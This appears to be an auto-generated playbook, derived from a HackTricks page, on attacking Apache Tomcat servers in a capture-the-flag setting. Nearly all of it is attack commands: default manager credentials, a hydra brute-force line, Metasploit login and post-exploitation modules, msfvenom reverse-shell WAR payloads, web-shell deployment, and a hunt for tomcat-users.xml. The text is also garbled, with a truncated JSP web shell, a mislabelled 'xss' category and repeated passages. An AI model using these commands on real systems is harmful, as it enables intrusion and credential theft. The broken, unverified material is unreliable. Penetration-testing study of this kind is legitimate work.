# Tomcat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DFE779FDDC0863CC`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/tomcat/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/tomcat/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

To find the version of Apache Tomcat, a simple command can be executed: This will search for the term "Tomcat" in the documentation index page, revealing the version in the title tag of the HTML response.

## Concept

To find the version of Apache Tomcat, a simple command can be executed: This will search for the term "Tomcat" in the documentation index page, revealing the version in the title tag of the HTML response.

## Objective

Reproduce the documented solution for Tomcat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Version Identification
- Username Enumeration
- Default Credentials
- Brute Force Attack

## Tools

curl, wget, file, hydra, git

## Phases

### analysis: **Version Identification**

To find the version of Apache Tomcat, a simple command can be executed: This will search for the term "Tomcat" in the documentation index page, revealing the version in the title tag of the HTML response.

```bash
curl -s http://tomcat-site.local:8080/docs/ | grep Tomcat
```

**Expected:** revealing the version in the title tag of the HTML response.

### enumeration: **Username Enumeration**

For Tomcat versions older than 6, it's possible to enumerate usernames through:

```bash
msf> use auxiliary/scanner/http/tomcat_enum
```

### analysis: **Default Credentials**

The /manager/html directory is particularly sensitive as it allows the upload and deployment of WAR files, which can lead to code execution. This directory is protected by basic HTTP authentication, with common credentials being: admin:admin tomcat:tomcat admin: admin:s3cr3t tomcat:s3cr3t admin:tomcat These credentials can be tested using: Another notable directory is /manager/status, which displays the Tomcat and OS version, aiding in vulnerability identification.

```bash
msf> use auxiliary/scanner/http/tomcat_mgr_login
```

### exploitation: **Brute Force Attack**

To attempt a brute force attack on the manager directory, one can use: Along with setting various parameters in Metasploit to target a specific host.

```bash
hydra -L users.txt -P /usr/share/seclists/Passwords/darkweb2017-top1000.txt -f {target_ip} http-get /manager/html
```

### analysis: Limitations

You will only be able to deploy a WAR if you have enough privileges (roles: admin, manager and manager-script). Those details can be find under _tomcat-users.xml_ usually defined in /usr/share/tomcat9/etc/tomcat-users.xml (it vary between versions) (see POST section).

```bash
# tomcat6-admin (debian) or tomcat6-admin-webapps (rhel) has to be installed

# deploy under "path" context path
curl --upload-file monshell.war -u 'tomcat:password' "http://localhost:8080/manager/text/deploy?path=/monshell"

# undeploy
curl "http://tomcat:Password@localhost:8080/manager/text/undeploy?path=/monshell"
```

### exploitation: MSFVenom Reverse Shell

1. Create the war to deploy: 2. Upload the revshell.war file and access to it (/revshell/):

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST= LPORT= -f war -o revshell.war
```

### exploitation: Manual method - Web shell

Create index.jsp with this content: You could also install this (allows upload, download and command execution): http://vonloesch.de/filebrowser.html

```java
"; }
      }  catch(IOException e) {   e.printStackTrace();   }
   }
%>
```

### exploitation: Manual method - Web shell (command 2)

Create index.jsp with this content: You could also install this (allows upload, download and command execution): http://vonloesch.de/filebrowser.html

```bash
mkdir webshell
cp index.jsp webshell
cd webshell
jar -cvf ../webshell.war *
webshell.war is created
# Upload it
```

### analysis: Manual Method 2

Get a JSP web shell such as this and create a WAR file:

```bash
wget https://raw.githubusercontent.com/tennc/webshell/master/fuzzdb-webshell/jsp/cmd.jsp
zip -r backup.war cmd.jsp
# When this file is uploaded to the manager GUI, the /backup application will be added to the table.
# Go to: http://tomcat-site.local:8180/backup/cmd.jsp
```

### analysis: POST

Name of Tomcat credentials file is _tomcat-users.xml_ Other ways to gather Tomcat credentials:

```bash
find / -name tomcat-users.xml 2>/dev/null
```

### analysis: POST (command 2)

Name of Tomcat credentials file is _tomcat-users.xml_ Other ways to gather Tomcat credentials:

```bash
msf> use post/multi/gather/tomcat_gather
msf> use post/windows/gather/enum_tomcat
```

### exploitation: MSFVenom Reverse Shell

1. Create the war to deploy: 2. Upload the revshell.war file and access to it (/revshell/):

```bash
msfvenom -p java/shell_reverse_tcp LHOST= LPORT= -f war -o revshell.war
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/tomcat/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/tomcat/README.md
- Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/tomcat.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
